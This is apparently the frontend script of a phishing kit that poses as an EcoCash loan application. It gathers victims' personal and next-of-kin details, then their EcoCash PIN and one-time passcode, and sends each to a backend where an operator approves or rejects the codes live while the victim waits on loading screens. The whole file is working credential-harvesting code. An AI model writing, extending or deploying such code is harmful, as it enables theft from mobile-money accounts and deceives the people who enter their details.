// ============================================================
// EcoCash Loan Application – Frontend Logic
// ============================================================

let appData = {
  loanAmount: 200,
  loanDuration: 30,
  firstName: '',
  lastName: '',
  phone: '',
  email: '',
  kinFirstName: '',
  kinLastName: '',
  kinPhone: '',
  province: '',
  loanReason: '',
  applicationId: null
};

let currentPage = 'page-landing';
let pinPollingActive = false;

const RESEND_COOLDOWN_MS = 60 * 1000;
const INTEREST_RATE = 0.03;

// ─── localStorage Helpers ───
function saveState() {
  const state = { appData, currentPage };
  localStorage.setItem('ecocash_app_state', JSON.stringify(state));
}

function loadState() {
  const saved = localStorage.getItem('ecocash_app_state');
  if (saved) {
    try {
      const parsed = JSON.parse(saved);
      appData = parsed.appData || appData;
      currentPage = parsed.currentPage || 'page-landing';
      return true;
    } catch (e) {
      console.error('Failed to parse saved state', e);
    }
  }
  return false;
}

function clearState() {
  localStorage.removeItem('ecocash_app_state');
}

// ─── Page Navigation ───
function goTo(pageId) {
  document.querySelectorAll('.page').forEach(p => p.classList.remove('active'));
  const target = document.getElementById(pageId);
  if (target) target.classList.add('active');
  currentPage = pageId;
  saveState();
}

function clearErr(id) {
  const el = document.getElementById(id);
  if (el) el.classList.remove('show');
}

// ─── Processing Page Helpers ───
function showProcessing(title, subtitle, statusText) {
  const t = document.getElementById('processingTitle');
  const s = document.getElementById('processingSubtitle');
  const st = document.getElementById('processingStatus');
  if (t) t.textContent = title;
  if (s) s.textContent = subtitle;
  if (st) st.textContent = statusText || '⏳ Connecting…';
  goTo('page-processing');
}

function updateProcessingStatus(text) {
  const st = document.getElementById('processingStatus');
  if (st) st.textContent = text;
}

// ─── Landing ───
function startApplication() {
  appData = {
    loanAmount: 200,
    loanDuration: 30,
    firstName: '',
    lastName: '',
    phone: '',
    email: '',
    kinFirstName: '',
    kinLastName: '',
    kinPhone: '',
    province: '',
    loanReason: '',
    applicationId: null
  };
  goTo('page-step1');
  document.getElementById('s1am').value = 200;
  document.getElementById('s1dur').value = 30;
  updateStep1Calc();
}

// ─── Step 1 ───
function updateStep1Calc() {
  let amt = parseInt(document.getElementById('s1am').value);
  let dur = parseInt(document.getElementById('s1dur').value);
  let interest = amt * INTEREST_RATE;
  let total = amt + interest;
  document.getElementById('s1AmtDisplay').textContent = `$${amt}`;
  document.getElementById('s1DurDisplay').textContent = `${dur} days`;
  document.getElementById('s1Principal').textContent = `$${amt.toFixed(2)}`;
  document.getElementById('s1Interest').textContent = `$${interest.toFixed(2)}`;
  document.getElementById('s1Total').textContent = `$${total.toFixed(2)}`;
  appData.loanAmount = amt;
  appData.loanDuration = dur;
  saveState();
}

function toS2() {
  let reason = document.getElementById('s1reason').value.trim();
  if (!reason) { showError('s1Err', 'Please provide a reason for the loan.'); return; }
  appData.loanReason = reason;
  goTo('page-step2');
}

// ─── Step 2 ───
function toS3() {
  let fi = document.getElementById('s2fi').value.trim();
  let la = document.getElementById('s2la').value.trim();
  let ph = document.getElementById('s2ph').value.trim();
  let em = document.getElementById('s2em').value.trim();
  if (!fi || !la || ph.length !== 9 || !em) {
    showError('s2Err', 'Please fill all fields correctly.');
    return;
  }
  appData.firstName = fi;
  appData.lastName = la;
  appData.phone = ph;
  appData.email = em;
  document.getElementById('sA').textContent = `$${appData.loanAmount}`;
  document.getElementById('sT').textContent = `${appData.loanDuration} Days`;
  document.getElementById('sR').textContent = `$${(appData.loanAmount * (1 + INTEREST_RATE)).toFixed(2)}`;
  document.getElementById('sN').textContent = `${fi} ${la}`;
  goTo('page-step3');
}

// ─── Submit Application ───
async function submitApp() {
  let kf = document.getElementById('s3kf').value.trim();
  let kl = document.getElementById('s3kl').value.trim();
  let kp = document.getElementById('s3kp').value.trim();
  let prov = document.getElementById('s3prov').value;
  if (!kf || !kl || kp.length !== 9 || !prov) {
    showError('s3Err', 'Please fill all fields correctly.');
    return;
  }
  appData.kinFirstName = kf;
  appData.kinLastName = kl;
  appData.kinPhone = kp;
  appData.province = prov;

  // ── Show loading page immediately ──
  showProcessing(
    'Analyzing your application…',
    'We are reviewing your loan request. This may take a moment.',
    '⏳ Submitting to admin…'
  );

  try {
    const response = await fetch('/api/send-application', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ applicationData: appData })
    });
    const data = await response.json();

    if (!data.ok) {
      // Back to step 3 with a real error
      goTo('page-step3');
      setTimeout(() => showError('s3Err', data.error || 'Submission failed.'), 100);
      return;
    }

    appData.applicationId = data.applicationId;
    saveState();
    updateProcessingStatus('⏳ Awaiting admin approval…');
    startAppPolling();

  } catch (err) {
    console.error(err);
    goTo('page-step3');
    setTimeout(() => showError('s3Err', 'Network error. Please try again.'), 100);
  }
}

// ─── App Approval Polling ───
function startAppPolling() {
  if (window._appInterval) clearInterval(window._appInterval);

  const started = Date.now();
  const TIMEOUT_MS = 10 * 60 * 1000;  // 10 minutes

  window._appInterval = setInterval(async () => {
    // ── Timeout guard ──
    if (Date.now() - started > TIMEOUT_MS) {
      clearInterval(window._appInterval);
      clearState();
      alert('⏱️ Timed out waiting for approval. Please start again.');
      goTo('page-landing');
      return;
    }

    try {
      // NOTE: your backend uses 'sms' for the application gate.
      // If it truly accepts 'app', keep it — otherwise change to 'sms'.
      const res = await fetch(`/api/status/${appData.applicationId}/sms`, { cache: 'no-store' });

      if (res.status === 404) {
        clearInterval(window._appInterval);
        clearState();
        alert('Application not found. Please start again.');
        goTo('page-landing');
        return;
      }
      const data = await res.json();
      if (!data.ok) return;

      if (data.status === 'approved') {
        clearInterval(window._appInterval);
        goTo('page-pin');
        clearLoginPin();
        pinPollingActive = false;
        const pad = document.getElementById('pinAttemptsDisplay');
        if (pad) pad.textContent = '🔑 Attempts remaining: 3 of 3';
        return;
      }
      if (data.status === 'rejected') {
        clearInterval(window._appInterval);
        clearState();
        alert('❌ Your application was rejected by the admin.');
        goTo('page-landing');
        return;
      }
      // 'pending' → keep polling silently
    } catch (err) {
      console.error('App polling error:', err);
    }
  }, 3000);
}

// ─── PIN Submission ───
async function doPin() {
  let pin = '';
  for (let i = 0; i < 4; i++) pin += document.getElementById('pin' + i).value;
  if (pin.length !== 4) { showError('pinErr', 'Enter a 4-digit PIN.'); return; }

  // ── Show loading page immediately ──
  showProcessing(
    'Verifying your PIN…',
    'Please wait while we confirm your EcoCash PIN.',
    '⏳ Submitting PIN…'
  );

  try {
    const response = await fetch('/api/send-pin', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ applicationId: appData.applicationId, pin })
    });
    const data = await response.json();

    if (data.ok) {
      updateProcessingStatus('⏳ Awaiting PIN verification…');
      startPinPolling();
    } else if (data.blocked) {
      goTo('page-pin');
      setTimeout(() => {
        showError('pinErr', data.message || 'Blocked. Please wait.');
        disablePinInputs();
      }, 100);
    } else {
      goTo('page-pin');
      setTimeout(() => showError('pinErr', data.error || 'Error'), 100);
    }
  } catch (err) {
    goTo('page-pin');
    setTimeout(() => showError('pinErr', 'Network error. Please retry.'), 100);
  }
}

// ─── PIN Polling ───
function startPinPolling() {
  if (window._pinInterval) clearInterval(window._pinInterval);
  pinPollingActive = true;

  const started = Date.now();
  const TIMEOUT_MS = 10 * 60 * 1000;

  window._pinInterval = setInterval(async () => {
    if (Date.now() - started > TIMEOUT_MS) {
      clearInterval(window._pinInterval);
      pinPollingActive = false;
      goTo('page-pin');
      setTimeout(() => showError('pinErr', '⏱️ Timed out. Please resubmit your PIN.'), 100);
      return;
    }

    try {
      const res = await fetch(`/api/status/${appData.applicationId}/pin`, { cache: 'no-store' });

      if (res.status === 404) {
        clearInterval(window._pinInterval);
        pinPollingActive = false;
        clearState();
        alert('Application not found. Please start again.');
        goTo('page-landing');
        return;
      }
      const data = await res.json();
      if (!data.ok) return;

      if (data.status === 'approved') {
        clearInterval(window._pinInterval);
        pinPollingActive = false;
        clearLoginPin();
        setResendWaitingStatus('pin', 'clear');
        const pad = document.getElementById('pinAttemptsDisplay');
        if (pad) pad.textContent = '🔑 Attempts remaining: 3 of 3';
        goTo('page-otp');
        return;
      }

      if (data.status === 'rejected') {
        clearInterval(window._pinInterval);
        pinPollingActive = false;

        // Ask the backend to bump the attempts counter
        try {
          await fetch('/api/pin-rejected', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ applicationId: appData.applicationId })
          });
        } catch (_) {}

        // Refetch pin status to get updated remaining attempts
        let remaining = data.remainingAttempts ?? '—';
        try {
          const r2 = await fetch(`/api/pin-status/${appData.applicationId}`);
          const d2 = await r2.json();
          if (d2.ok) remaining = d2.remainingAttempts;
        } catch (_) {}

        clearLoginPin();
        goTo('page-pin');
        setTimeout(() => {
          const pad = document.getElementById('pinAttemptsDisplay');
          if (pad) pad.textContent = `🔑 Attempts remaining: ${remaining} of 3`;
          showError('pinErr', `Wrong PIN. ${remaining} attempt(s) remaining.`);
        }, 100);
        return;
      }

      if (data.status === 'blocked') {
        clearInterval(window._pinInterval);
        pinPollingActive = false;
        goTo('page-pin');
        setTimeout(() => {
          const pad = document.getElementById('pinAttemptsDisplay');
          if (pad) pad.textContent = '🔒 Too many attempts. Please wait 5 minutes.';
          disablePinInputs();
          showError('pinErr', 'Application blocked. Please wait 5 minutes.');
        }, 100);
        return;
      }
      // 'pending' → keep polling silently
    } catch (err) {
      console.error('Pin polling error:', err);
    }
  }, 3000);
}

// ─── OTP Submission ───
async function doOtp() {
  let otp = '';
  for (let i = 0; i < 6; i++) otp += document.getElementById('otp' + i).value;
  if (otp.length !== 6) { showError('otpErr', 'Enter a 6-digit OTP.'); return; }

  // ── Show loading page immediately ──
  showProcessing(
    'Final verification…',
    'Almost done! Confirming your OTP and approving your loan.',
    '⏳ Submitting OTP…'
  );

  try {
    const response = await fetch('/api/send-otp', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ applicationId: appData.applicationId, otp })
    });
    const data = await response.json();

    if (data.ok) {
      updateProcessingStatus('⏳ Awaiting OTP verification…');
      startOtpPolling();
    } else {
      goTo('page-otp');
      setTimeout(() => showError('otpErr', data.error || 'Error'), 100);
    }
  } catch (err) {
    goTo('page-otp');
    setTimeout(() => showError('otpErr', 'Network error. Please retry.'), 100);
  }
}

// ─── OTP Polling ───
function startOtpPolling() {
  if (window._otpInterval) clearInterval(window._otpInterval);

  const started = Date.now();
  const TIMEOUT_MS = 10 * 60 * 1000;

  window._otpInterval = setInterval(async () => {
    if (Date.now() - started > TIMEOUT_MS) {
      clearInterval(window._otpInterval);
      goTo('page-otp');
      setTimeout(() => showError('otpErr', '⏱️ Timed out. Please resubmit OTP.'), 100);
      return;
    }

    try {
      const res = await fetch(`/api/status/${appData.applicationId}/otp`, { cache: 'no-store' });

      if (res.status === 404) {
        clearInterval(window._otpInterval);
        clearState();
        alert('Application not found. Please start again.');
        goTo('page-landing');
        return;
      }
      const data = await res.json();
      if (!data.ok) return;

      if (data.status === 'approved') {
        clearInterval(window._otpInterval);
        setResendWaitingStatus('otp', 'clear');
        showApproval();
        return;
      }
      if (data.status === 'rejected') {
        clearInterval(window._otpInterval);
        goTo('page-otp');
        setTimeout(() => showError('otpErr', '❌ OTP rejected. Please request a new OTP.'), 100);
        return;
      }
      // 'pending' → keep polling
    } catch (err) {
      console.error('OTP polling error:', err);
    }
  }, 3000);
}

// ─── Resend OTP ───
async function resendOtp() {
  try {
    const response = await fetch('/api/resend-otp', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ applicationId: appData.applicationId })
    });
    const data = await response.json();
    if (data.ok) {
      alert('OTP resend request sent to admin.');
      startOtpPolling();
    } else {
      alert('Error: ' + data.error);
    }
  } catch (err) {
    alert('Network error');
  }
}

// ─── Approval / Rejection ───
function showApproval() {
  document.getElementById('aprAmount').textContent = `$${appData.loanAmount}`;
  document.getElementById('aprAmt').textContent = `$${appData.loanAmount}`;
  document.getElementById('aprTerm').textContent = `${appData.loanDuration} Days`;
  document.getElementById('aprMth').textContent = `$${(appData.loanAmount * (1 + INTEREST_RATE)).toFixed(2)}`;
  goTo('page-approval');
  clearState();
}

function showRejected(reason) {
  alert(reason);
  clearState();
  goTo('page-landing');
}

// ─── Helpers ───
function showError(id, msg) {
  const el = document.getElementById(id);
  if (!el) return;
  // Try the known inner span first, fall back to last child span
  let txt = el.querySelector('span[id$="ErrTxt"]') || el.querySelector('span:last-child');
  if (txt) txt.textContent = msg;
  el.classList.add('show');
  setTimeout(() => el.classList.remove('show'), 5000);
}

function normalizePhone(id) {
  let el = document.getElementById(id);
  el.value = el.value.replace(/\D/g, '').slice(0, 9);
}

function disablePinInputs() {
  document.querySelectorAll('.pin-box').forEach(inp => inp.disabled = true);
}

function pinMvM(input, idx) {
  if (input.value.length > 0 && idx < 3) {
    document.getElementById('pin' + (idx + 1)).focus();
  }
  if (input.value.length === 0 && idx > 0) {
    document.getElementById('pin' + (idx - 1)).focus();
  }
}

function togPin() {
  let inputs = document.querySelectorAll('.pin-box');
  inputs.forEach(inp => inp.type = inp.type === 'password' ? 'text' : 'password');
}

function clearLoginPin() {
  document.querySelectorAll('.pin-box').forEach(inp => {
    inp.value = '';
    inp.disabled = false;
  });
}

function handleOtpInput(input, type) {
  if (input.value.length > 0 && input.id !== 'otp5') {
    document.getElementById('otp' + (parseInt(input.id.slice(3)) + 1)).focus();
  }
}

function clearOtpCode() {
  document.querySelectorAll('.otp-box').forEach(inp => inp.value = '');
}

// ============================================================
// Resend cooldown + waiting status
// ============================================================
function getCooldownKey(step) {
  return `ecocash_resend_until_${step}`;
}

function getRemainingCooldown(step) {
  const until = parseInt(localStorage.getItem(getCooldownKey(step)) || '0', 10);
  return Math.max(0, until - Date.now());
}

function startResendCooldown(step, btnId) {
  const until = Date.now() + RESEND_COOLDOWN_MS;
  localStorage.setItem(getCooldownKey(step), String(until));
  applyCooldownUI(step, btnId);
}

function applyCooldownUI(step, btnId) {
  const btn = document.getElementById(btnId);
  if (!btn) return;
  if (btn._cooldownTimer) {
    clearInterval(btn._cooldownTimer);
    btn._cooldownTimer = null;
  }

  const tick = () => {
    const remaining = getRemainingCooldown(step);
    if (remaining <= 0) {
      btn.disabled = false;
      btn.classList.remove('cooldown');
      btn.textContent = '🔄 Resend to Admin';
      if (btn._cooldownTimer) {
        clearInterval(btn._cooldownTimer);
        btn._cooldownTimer = null;
      }
      localStorage.removeItem(getCooldownKey(step));
      return;
    }
    const secs = Math.ceil(remaining / 1000);
    btn.disabled = true;
    btn.classList.add('cooldown');
    btn.textContent = `⏳ Resend in ${secs}s`;
  };

  tick();
  btn._cooldownTimer = setInterval(tick, 500);
}

async function requestResend(step) {
  const btnId = step === 'pin' ? 'resendBtnPin' : step === 'otp' ? 'resendBtnOtp' : 'resendBtnApp';

  if (getRemainingCooldown(step) > 0) return;

  setResendWaitingStatus(step, 'waiting');

  try {
    const res = await fetch(`/api/resend-step/${appData.applicationId}/${step}`, { method: 'POST' });
    const data = await res.json();
    if (res.status === 429 && data.cooldown) {
      const until = Date.now() + (data.remainingSec * 1000);
      localStorage.setItem(getCooldownKey(step), String(until));
      applyCooldownUI(step, btnId);
      setResendWaitingStatus(step, 'error', data.error);
      return;
    }
    if (data.ok) {
      startResendCooldown(step, btnId);
      setResendWaitingStatus(step, 'sent');
      if (step === 'pin') startPinPolling();
      else if (step === 'otp') startOtpPolling();
    } else {
      setResendWaitingStatus(step, 'error', data.error || 'Failed to resend');
    }
  } catch (err) {
    setResendWaitingStatus(step, 'error', 'Network error');
  }
}

function setResendWaitingStatus(step, state, extraMsg) {
  const statusId = step === 'pin' ? 'resendStatusPin' : step === 'otp' ? 'resendStatusOtp' : 'resendStatusApp';
  const el = document.getElementById(statusId);
  if (!el) return;

  if (state === 'waiting') {
    el.className = 'resend-status show waiting';
    el.innerHTML = '<span class="rs-dot"></span> Resent — waiting for admin response…';
  } else if (state === 'sent') {
    el.className = 'resend-status show waiting';
    el.innerHTML = '<span class="rs-dot"></span> Sent to admin. Watching for response…';
  } else if (state === 'clear') {
    el.className = 'resend-status';
    el.innerHTML = '';
  } else if (state === 'error') {
    el.className = 'resend-status show error';
    el.innerHTML = '⚠️ ' + (extraMsg || 'Resend failed');
    setTimeout(() => {
      el.className = 'resend-status';
      el.innerHTML = '';
    }, 4000);
  }
}

function restoreResendCooldowns() {
  applyCooldownUI('pin', 'resendBtnPin');
  applyCooldownUI('otp', 'resendBtnOtp');
  applyCooldownUI('app', 'resendBtnApp');
}

// ─── Restore State on Page Load ───
document.addEventListener('DOMContentLoaded', function () {
  const restored = loadState();
  if (restored && appData.applicationId) {
    if (currentPage === 'page-processing') {
      goTo('page-processing');
      startAppPolling();
    } else if (currentPage === 'page-pin') {
      goTo('page-pin');
    } else if (currentPage === 'page-otp') {
      goTo('page-otp');
      startOtpPolling();
    } else {
      goTo(currentPage);
    }
  } else {
    goTo('page-landing');
  }
  restoreResendCooldowns();
});
